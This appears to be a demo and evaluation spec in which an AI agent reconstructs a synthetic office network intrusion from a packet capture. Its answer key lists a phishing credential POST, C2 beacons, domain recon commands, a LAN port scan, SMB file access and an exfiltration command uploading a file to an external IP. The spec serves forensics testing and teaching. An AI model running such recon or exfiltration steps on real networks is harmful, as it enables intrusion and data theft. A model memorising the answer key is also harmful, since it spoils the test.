# Demo 01: Network intrusion from a pcap

What this shows: the agent takes a packet capture and, in about 2 minutes, turns it into a full incident story. The story runs phishing, credential theft, C2 beaconing, recon, a LAN scan, SMB access and exfiltration.

## Upload
`files/incident.pcap` (1.6 MB, 2772 packets, 2026-11-03 09:12-09:32 UTC)

## Prompt
> Here is a packet capture from our office network; we think one workstation is compromised. What happened? Give me a timeline, the indicators and what to do next.

Follow-up: *Now write Suricata rules and a one-page incident summary for management.*

## A good answer contains
- **Victim**: 10.13.37.21 = WS-DEMO-21, user `alex.demo` (domain DEMO / corp.demo-office.test).
- **09:14:10** DNS `demo-0ffice.test` (zero instead of "o", a lookalike of `demo-office.test`) -> 203.0.113.45. It was reached from webmail (Referer `https://webmail.demo-office.test/`). The request was `GET /invoices/view?id=INV-2026-114`, a fake login page.
- **09:14:35** cleartext credential in an HTTP form POST to `http://demo-0ffice.test/invoices/login`: `username=alex.demo@demo-office.test`, `password=Autumn-Demo-2026!`. The server replied with a 302 to the download.
- **09:14:35** download `invoice.zip` (531 bytes). It holds only `Invoice_2026-114.pdf`, a harmless decoy PDF ("Invoice 2026-114"). There is nothing executable in it.
- **C2**: `cdn-telemetry-sync.test` -> 198.51.100.77, DNS TTL 60.
  - 15 TLS 1.3 beacons on 443 from 09:17:30 to 09:31:35, every ~60 s (58-63 s jitter), all with near-identical sizes.
  - C2 JA3 `da9ef76ace161e4e113ea4ac4b1b0b93` / JA4 `t13d240800_1763553f7958_276ee71c102e`. This differs from the browser JA3 `7f805430de1e7d98b1de033adb58cf46` / JA4 `t13d1514h2_8daaf6152771_bc9a4605e104`. The C2 hello has no ALPN.
- **HTTP POSTs to `/api/v2/telemetry`** (UA `Mozilla/5.0 (Windows NT 10.0; Win64; x64) TelemetrySync/2.1`). Each body is base64:
  - 09:15:30 check-in: `hostname: WS-DEMO-21`, `whoami: demo\alex.demo`, Windows 11 10.0.22631, IP 10.13.37.21, groups incl. `DEMO\Finance-RW`. The reply task is b64 `recon domain`.
  - 09:19:05 recon: `nltest /dclist` -> DC-DEMO-01 10.13.37.10. `net group "Domain Admins"` -> Administrator, da.demo, svc-backup. `net view \\10.13.37.5` -> Finance, Shared, IT$. The reply task is b64 `portscan 10.13.37.0/24 445,3389`.
  - 09:23:30 results: the scan results, ADMIN$ denied, Finance OK, `copied \\10.13.37.5\Finance\Q4\backup_q4.7z 307200 bytes`. The reply task is b64 `upload backup_q4.7z http://203.0.113.99/upload/`.
- **09:21:05 SYN scan**: 10.13.37.1-254, ports 445 and 3389, 506 probes in ~1.5 s (window 1024).
  - Open: 10.13.37.5:445, 10.13.37.10:445+3389, 10.13.37.22:445, 10.13.37.23:3389.
  - In Zeek: 492 S0, 9 REJ, 5 RSTO.
- **09:22:40 SMB to 10.13.37.5** (FS-DEMO-05), NTLM as `DEMO\alex.demo` from WS-DEMO-21.
  - Tree connect `\\10.13.37.5\ADMIN$` and `C$` were both ACCESS_DENIED.
  - `\\10.13.37.5\Finance` succeeded.
  - It then read `Q4\backup_q4.7z` (307200 bytes).
- **09:26:12 exfil**: `PUT http://203.0.113.99/upload/backup_q4.7z` sent straight to the IP (no DNS), UA `curl/8.9.1`, 307200 bytes (300 KiB, 7z magic). The reply was `201 Created`. The file is the same as the SMB read: same size, SHA-256 `e186bda12d2f3b342880880b9ec741261cd79b5c94a1c88b7d8b3123b9c1ec25`.
- **Background that is normal**: other hosts .22/.23 doing DNS, HTTPS to `*.example` / webmail, NTP to the DC, intranet HTTP, and `jamie.demo` mapping `\\10.13.37.5\Shared`.
- **Next steps**:
  - Isolate WS-DEMO-21.
  - Reset alex.demo's password and revoke sessions.
  - Block both `.test` domains and the 3 external IPs.
  - Check proxy/DNS logs for other victims.
  - Review FS-DEMO-05 access logs and treat the Finance Q4 data as leaked.
  - Hunt for the JA3/JA4 and the UA.
  - Image the host to find the implant. The pcap does not show how it ran: the zip is a decoy.

## Tools it will likely use
zeek (conn/dns/http/ssl/files/smb_mapping/smb_files/ntlm logs), tshark (HTTP objects, form data, SNI, JA3/JA4), python/base64 decoding, maybe ja4plus, suricata, duckdb/pandas for beacon intervals.

## Expected run time
1-3 minutes.

## How it was made / safety
- `src/gen_pcap.py` crafts every packet with scapy, with full TCP handshakes and teardowns and correct checksums. It uses a fixed seed and a fixed date. `src/build.sh` rebuilds it in a `python:3.12-slim` container.
- Everything is synthetic: RFC1918 + documentation IPs, `.test` domains, fictional people/hosts.
- The "exfil" file is random bytes behind a 7z magic header. The download is a decoy PDF. There is no executable, malware-like or MZ content anywhere.
- The NTLMv2 responses are random bytes. They do not crack to anything.

## Validated (on this Mac, in containers)
- **Zeek** (`zeek/zeek`, `zeek -C -r`): no weird.log. Checked http, dns, ssl (15 C2 SNI entries), files, smb_mapping, smb_files and ntlm entries, the scan conn states and the C2 DNS times listed above. The same 307200-byte 7z appears via SMB and via HTTP PUT.
- **tshark 4.4** (debian trixie): the JA3/JA4 values above, the cleartext form POST body, and 0 bad-checksum or expert-error packets.
- **Not validated** (cut for time): Suricata alerts, Zeek-computed file hashes (the SHA-256 above was computed from the generator data), and a run in the real sandbox.
